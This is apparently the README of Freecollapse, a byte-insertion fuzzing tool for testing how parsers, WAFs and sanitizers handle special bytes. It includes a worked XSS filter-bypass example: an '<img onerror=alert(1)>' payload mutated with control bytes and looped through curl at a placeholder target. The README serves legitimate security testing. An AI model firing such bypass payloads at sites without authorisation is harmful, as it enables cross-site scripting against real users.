# Freecollapse

> Byte-insertion payload generator for security testing and parser analysis.

<p align="center">
  <img src="./statics/freecollapse.png" width="700">
</p>

---

## Why

Freecollapse takes an input string and generates mutations by inserting byte values at every position — or specific ones you choose.

The idea comes from a real problem in web security testing: parsers, WAFs, and sanitizers often behave differently depending on *where* a special byte appears. Freecollapse makes it easy to generate all those variations automatically and pipe them into your testing workflow.

The name and concept are inspired by [reCollapse](https://github.com/0xacb/recollapse) — a great tool focused on URL normalization fuzzing. Freecollapse takes the same core idea but extends it: not just URLs, not just fixed positions, but arbitrary input with full control over byte ranges and insertion indices.

---

## Install

```bash
git clone https://github.com/abysseraphim/Freecollapse.git
cd Freecollapse
python3 freecollapse.py --help
```

No external dependencies.

---

## Usage

```
python3 freecollapse.py -t <input> -r <byte-range> [options]
```

| Option | Description |
|--------|-------------|
| `-t` | Input string inline |
| `-f` | Input file (one string per line) |
| `-r` | Byte range or list — e.g. `0x41-0x5A` or `0x25,0x26,0x3C` |
| `-i` | Specific insertion positions — e.g. `0,2,4` or `1-3` |
| `-p` | Max mutations per position |
| `--encode` | Encoding mode: `none` / `url` / `html` / `unicode` |
| `-o` | Save output to file |
| `-v` | Verbose — shows position, byte, and before/after |

---

## Encodings

| Mode | Example output |
|------|----------------|
| `none` | `te<st` |
| `url` | `te%3Cst` |
| `html` | `te&#x3C;st` |
| `unicode` | `te\u003Cst` |

---

## Examples

### Basic mutation

Insert all printable ASCII letters into `test`:

```bash
python3 freecollapse.py -t test -r 0x41-0x5A
```

```
Atest
Btest
...
teAst
teBst
...
```

---

### Verbose mode

See exactly what's happening at each position:

```bash
python3 freecollapse.py -t test -r 0x41-0x43 -v
```

```
[0] none 0x41 'test' -> 'Atest'
[0] none 0x42 'test' -> 'Btest'
[1] none 0x41 'test' -> 'tAest'
...
```

---

### Real example: XSS filter bypass — fuzzing an `<img>` tag

During a pentest you've confirmed that `<img src=x onerror=alert(1)>` gets filtered. You want to test if inserting special bytes *inside the tag* causes the parser to misinterpret it — potentially bypassing the filter while still triggering the handler.

**Base payload:**

```
<img src=x onerror=alert(1)>
```

**Goal:** fuzz the characters between `img` and `src` — position 4, right after `<img`.

Common bypass candidates: whitespace variants, null byte, form feed, vertical tab — bytes `0x00-0x20` cover all of them.

```bash
python3 freecollapse.py \
  -t '<img src=x onerror=alert(1)>' \
  -r 0x00-0x20 \
  -i 4 \
  --encode url \
  -v
```

Each generated payload inserts one byte at position 4 (between `img` and ` src`):

```
[4] url 0x00 '<img src=x onerror=alert(1)>' -> '<img%00src=x onerror=alert(1)>'
[4] url 0x09 '<img src=x onerror=alert(1)>' -> '<img%09src=x onerror=alert(1)>'
[4] url 0x0A '<img src=x onerror=alert(1)>' -> '<img%0Asrc=x onerror=alert(1)>'
[4] url 0x0C '<img src=x onerror=alert(1)>' -> '<img%0Csrc=x onerror=alert(1)>'
[4] url 0x0D '<img src=x onerror=alert(1)>' -> '<img%0Dsrc=x onerror=alert(1)>'
...
```

Pipe directly into a fuzzer or `curl`:

```bash
python3 freecollapse.py \
  -t '<img src=x onerror=alert(1)>' \
  -r 0x00-0x20 \
  -i 4 \
  --encode url \
  | while read payload; do
      curl -s -o /dev/null -w "%{http_code} $payload\n" \
        "https://target.example.com/search?q=$payload"
    done
```

---

### Process a wordlist

```bash
python3 freecollapse.py \
  -f payloads.txt \
  -r 0x25,0x26,0x3C,0x3E \
  --encode url \
  -o mutated.txt
```

---

## How it works

```
Input string
     |
     v
Byte range parser     <-- validates 0xNN ranges and lists
     |
     v
Mutation engine       <-- inserts each byte at each position
     |
     v
Encoding layer        <-- none / url / html / unicode
     |
     v
Output                <-- stdout + optional file
```

Generator-based: output starts immediately, no buffering. Works fine with large inputs and wide byte ranges.

---

## Roadmap

- [ ] JSON output mode
- [ ] Custom mutation rules
- [ ] Payload templates
- [ ] Filtering / dedup engine
- [ ] Plugin support

---

## Disclaimer

Use only against systems and applications you have explicit permission to test.

---

## Author

**Soroush Maleki** — Application Security Researcher / Developer  
GitHub: [abysseraphim](https://github.com/abysseraphim)
